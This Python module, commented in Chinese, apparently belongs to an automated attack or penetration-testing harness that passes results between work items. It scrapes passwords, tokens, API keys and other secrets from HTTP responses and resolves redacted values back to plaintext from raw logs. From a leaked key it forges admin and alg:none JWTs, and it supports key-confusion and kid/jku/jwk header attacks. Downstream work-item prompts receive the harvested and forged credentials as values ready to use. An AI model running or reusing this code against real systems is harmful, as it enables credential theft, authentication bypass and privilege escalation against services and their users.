#!/usr/bin/env python3
"""工作项之间传递结构化输出值的机制（敏感值仅保留日志行引用，派发时现场解析，同名异值标为 ambiguous）。"""
import base64
import hashlib
import hmac
import json
import os
import re
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
_MVP = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "mvp")
if _MVP not in sys.path:
    sys.path.insert(0, _MVP)

import confidentiality as _conf
import http_common as _http_common

_INTERESTING_KEY_RE = re.compile(
    r"(secret|password|passwd|pwd|token|api[_-]?key|apikey|private[_-]?key|credential|"
    r"dsn|connection[_-]?string|key[_-]?path|backup[_-]?key|restore[_-]?endpoint|session[_-]?id|access[_-]?key)",
    re.I,
)
_MIN_LEN, _MAX_LEN = 6, 400
_NOT_A_VALUE = re.compile(r"^(true|false|null|none|n/a|unknown|disabled|enabled|\d{1,3})$", re.I)
_KV_FALLBACK_RE = re.compile(
    r"""(?im)^\s*([a-z_][a-z0-9_.\-]{2,40})\s*[:=]\s*(?:"([^"\r\n<>]{6,400})"|'([^'\r\n<>]{6,400})'|([^\s"'<>;(){}]{6,400}))\s*(?:#.*)?$"""
)

def _is_redacted_secret(val) -> bool:
    if isinstance(val, (bytes, bytearray)):
        s = bytes(val).decode("utf-8", "ignore").strip()
    elif isinstance(val, str):
        s = val.strip()
    else:
        return False
    if not s:
        return False
    low = s.lower()
    return _conf._is_redacted(s) or any(tok in low for tok in ("<redacted", "[redacted", "<jwt_redacted>"))

def _shape_ok(s):
    if not isinstance(s, str):
        return False
    s = s.strip()
    return _MIN_LEN <= len(s) <= _MAX_LEN and not _NOT_A_VALUE.match(s) and not _is_redacted_secret(s) and "\n" not in s and "  " not in s

def _evidence(raw, value, limit=140):
    if not raw or value not in raw:
        return None
    i = raw.find(value)
    snippet = " ".join(raw[max(0, i - 40): min(len(raw), i + len(value) + 40)].split())
    return {"offset": i, "snippet": snippet[:limit]}

def _walk_json(obj, path=""):
    if isinstance(obj, dict):
        for k, v in obj.items():
            yield from _walk_json(v, f"{path}.{k}" if path else str(k))
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            yield from _walk_json(v, f"{path}[{i}]")
    elif isinstance(obj, str):
        yield path, obj

def extract(body):
    """从响应文本提取可传递值，返回 {name: {'state': 'resolved', 'value': ..., 'evidence': {...}}}。"""
    if not body or not isinstance(body, str):
        return {}
    try:
        obj = json.loads(body)
    except Exception:                                             # noqa: BLE001
        obj = None
    if obj is not None:
        pairs = ((path, path.rsplit(".", 1)[-1], val) for path, val in _walk_json(obj) if path)
    else:
        pairs = ((m.group(1), m.group(1), m.group(2) or m.group(3) or m.group(4) or "") for m in _KV_FALLBACK_RE.finditer(body))
    out = {}
    for key, check_key, value in pairs:
        if _INTERESTING_KEY_RE.search(check_key) and _shape_ok(value) and (ev := _evidence(body, value)) is not None:
            out[key] = {"state": "resolved", "value": value, "evidence": ev}
    return out

def _coerce_record(rec):
    if isinstance(rec, dict):
        return rec
    if isinstance(rec, str) and _shape_ok(rec.strip()):
        return {"state": "resolved", "value": rec.strip(), "evidence": None}
    return None

def merge(into, more):
    """将新输出并入已有表：同名异值时降级为 state=ambiguous 并保留候选，非 dict 安全归一化或跳过。"""
    if not isinstance(into, dict):
        into = {}
    if not isinstance(more, dict):
        return into
    for name, raw_rec in more.items():
        rec = _coerce_record(raw_rec)
        if rec is None:
            continue
        prev = _coerce_record(into.get(name))
        if prev is None:
            into[name] = rec
            continue
        ps, rs = prev.get("state"), rec.get("state")
        has_ref = ps == "ref" or rs == "ref"
        same = (
            (ps == "ref" and rs == "ref" and prev.get("ref") == rec.get("ref") and (prev.get("name") or name) == (rec.get("name") or name))
            if has_ref else (prev.get("value") == rec.get("value") and ps == rs)
        )
        if same:
            if not isinstance(into.get(name), dict):
                into[name] = prev
            continue
        prev_cands = prev.get("candidates")
        base_cand = prev if has_ref else {"value": prev.get("value"), "evidence": prev.get("evidence")}
        cands = list(prev_cands) if (isinstance(prev_cands, list) and prev_cands) else [base_cand]
        cands.append(rec if has_ref else {"value": rec.get("value"), "evidence": rec.get("evidence")})
        into[name] = {"state": "ambiguous", "candidates": cands}
    return into


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")

def _jwt_signing_input(claims, alg="HS256", extra_headers=None) -> bytes:
    header = {"alg": str(alg), "typ": "JWT"}
    if isinstance(extra_headers, dict):
        header.update({hk.strip(): hv for hk, hv in extra_headers.items() if isinstance(hk, str) and hk.strip()})
    payload = {"sub": "admin", "role": "admin"} if claims is None else claims
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    return f"{h}.{p}".encode("ascii")

def _jwt_claims(value):
    if not isinstance(value, str) or value.count(".") != 2:
        return None
    return _http_common.b64url_decode_json_dict(value.split(".")[1])

def _annotate(name, value):
    claims = _jwt_claims(value)
    if not claims:
        return ""
    bits = []
    for k in ("role", "scope", "scp", "sub", "uid", "iss", "aud"):
        v = claims.get(k)
        if isinstance(v, str) and v:
            bits.append(f"{k}={v}")
        elif isinstance(v, list):
            bits.append(f"{k}={','.join(str(x) for x in v if x)}")
    if isinstance(exp := claims.get("exp"), (int, float)):
        left = int(exp - time.time())
        if left <= 0:
            bits.append("已过期")
        elif left < 3600:
            bits.append(f"{left // 60 + 1} 分钟后过期")
    return f"  （JWT 内容：{' '.join(bits)}）" if bits else ""

def forge_jwt_advanced(claims, *, alg: str = "HS256", secret: bytes | str = b"",
                       extra_headers: dict | None = None, rsa_private_pem: bytes | str | None = None) -> str:
    """D11: 高级 JWT 构造器（支持 raw bytes HS256 密钥混淆/空密钥、自定义 kid/jku/jwk 头与 RS256 签名）。"""
    signing_input = _jwt_signing_input(claims, alg=alg, extra_headers=extra_headers)
    alg_u = str(alg or "").upper()
    if alg_u == "NONE":
        return signing_input.decode("ascii") + "."
    if alg_u == "HS256":
        if _is_redacted_secret(secret):
            raise ValueError("refusing to sign JWT with redacted placeholder")
        key_bytes = secret if isinstance(secret, (bytes, bytearray)) else str(secret).encode("utf-8")
        sig = hmac.new(bytes(key_bytes), signing_input, hashlib.sha256).digest()
        return signing_input.decode("ascii") + "." + _b64url_encode(sig)
    if alg_u == "RS256":
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import padding
        pem_bytes = rsa_private_pem if isinstance(rsa_private_pem, (bytes, bytearray)) else str(rsa_private_pem or "").encode("utf-8")
        priv = serialization.load_pem_private_key(bytes(pem_bytes), password=None)
        return signing_input.decode("ascii") + "." + _b64url_encode(priv.sign(signing_input, padding.PKCS1v15(), hashes.SHA256()))
    raise ValueError(f"unsupported alg: {alg}")

def forge_jwt(secret, claims=None, alg="HS256"):
    return forge_jwt_advanced(claims, alg=alg, secret=secret)

def forge_tampered_jwt(claims) -> str:
    return _jwt_signing_input(claims, alg="HS256").decode("ascii") + "." + _b64url_encode(b"\xde\xad\xbe\xef" * 8)

def derive_extra(outputs):
    """从已有值推导可直接用的新值（如泄露 JWT 对称密钥 → 签发 admin 与 alg:none 令牌）。"""
    if not isinstance(outputs, dict):
        return {}
    secret = secret_name = None
    for name, raw_rec in outputs.items():
        rec = _coerce_record(raw_rec)
        if rec is None or rec.get("state") != "resolved" or not rec.get("value"):
            continue
        ln = name.lower()
        if any(k in ln for k in ("jwt", "token", "signing", "hmac")) and ("secret" in ln or ln.endswith("key")):
            if not _is_redacted_secret(cand := str(rec["value"])):
                secret, secret_name = cand, name
                break
    if not secret:
        return {}
    try:
        tok = forge_jwt(secret)
    except Exception:                                             # noqa: BLE001
        return {}
    out = {"forged.admin_token": {"state": "resolved", "value": tok, "evidence": {"derived_from": secret_name, "note": "用泄露的 JWT 密钥签的 admin 令牌（harness 推导）"}}}
    try:
        out["forged.alg_none_token"] = {"state": "resolved", "value": forge_jwt(secret, alg="none"), "evidence": {"derived_from": secret_name, "note": "alg:none 的无签名令牌（harness 推导）"}}
    except Exception:                                             # noqa: BLE001
        pass
    return out

def render_for_consumer(outputs, max_items=8, max_value_len=120):
    """将 state=resolved 的输出渲染为下游工作项文本；ambiguous 条目不注入。"""
    if not isinstance(outputs, dict) or not outputs:
        return ""
    try:
        if derived := derive_extra(outputs):
            outputs = {**outputs, **derived}
    except Exception:                                             # noqa: BLE001
        pass
    rows = []
    for name, raw_rec in sorted(outputs.items()):
        rec = _coerce_record(raw_rec)
        if rec is None or rec.get("state") != "resolved":
            continue
        raw_v = rec.get("value")
        v = "" if raw_v is None else str(raw_v)
        if not ((v.count(".") == 2 and v.startswith("eyJ")) or len(v) > 150) and len(v) > max_value_len:
            v = v[:max_value_len] + "…"
        rows.append("  %-28s = %s%s" % (name, v, _annotate(name, str(raw_v or ""))))
        if len(rows) >= max_items:
            break
    return ("\n【之前的工作项确认过下面这些值（可以直接拿来用）】\n" + "\n".join(rows) + "\n") if rows else ""


def _body_from_result_head(rec):
    rh = rec.get("result_head")
    if not isinstance(rh, str) or not rh:
        return ""
    try:
        d = json.loads(rh)
    except Exception:                                             # noqa: BLE001
        return rh
    if isinstance(d, dict):
        for k in ("body_head", "body", "data"):
            if isinstance(v := d.get(k), str) and v:
                return v
    return rh

def extract_from_record(rec, ref):
    if not isinstance(rec, dict) or not (found := extract(_body_from_result_head(rec))):
        return {}
    redacted = str(rec.get("evidence_body") or "")
    out = {}
    for name, item in found.items():
        if not (v := item.get("value")):
            continue
        if v in redacted:
            out[name] = item
        else:
            ev_obj = item.get("evidence")
            if isinstance(ev_obj, dict) and isinstance(ev_obj.get("snippet"), str):
                ev_obj = dict(ev_obj, snippet=ev_obj["snippet"].replace(str(v), "<REDACTED>"))
            out[name] = {"state": "ref", "ref": ref, "name": name, "evidence": ev_obj,
                         "hint": "值只在原始响应里（脱敏层抹掉了），派发时按引用取"}
    return out

def resolve_ref(ref, name, *, rundir=None):
    """按引用（'log:logs/l2-xxx.jsonl#L5' 或路径）解析明文值；传入 rundir 时委托 state.resolve_evidence_ref。"""
    if not ref or "#L" not in str(ref):
        return None
    import state as _state
    ref_s, rec = str(ref), None
    if rundir:
        try:
            res = _state.resolve_evidence_ref(rundir, ref_s)
        except Exception:                                         # noqa: BLE001
            return None
        rec = res.get("record") if isinstance(res, dict) and res.get("ok") else None
    else:
        parsed = _state.parse_evidence_ref(ref_s)
        if parsed is not None:
            raw_path, want = parsed
        else:
            raw_path, _, line_s = ref_s.rpartition("#L")
            try:
                want = int(line_s)
            except ValueError:
                return None
        try:
            with open(raw_path, encoding="utf-8", errors="replace") as fh:
                for idx, line in enumerate(fh, 1):
                    if idx == want:
                        rec = json.loads(line)
                        break
        except Exception:                                         # noqa: BLE001
            return None
    if not isinstance(rec, dict):
        return None
    item = extract(_body_from_result_head(rec)).get(name)
    return item["value"] if item else None

def resolve_all(outputs, *, rundir=None):
    if not isinstance(outputs, dict):
        return {}
    out = {}
    for name, raw_rec in outputs.items():
        rec = _coerce_record(raw_rec)
        if rec is None:
            continue
        if rec.get("state") == "resolved":
            out[name] = rec
        elif rec.get("state") == "ref" and (v := resolve_ref(rec.get("ref"), rec.get("name") or name, rundir=rundir)) is not None:
            out[name] = {"state": "resolved", "value": v, "evidence": rec.get("evidence")}
    return out
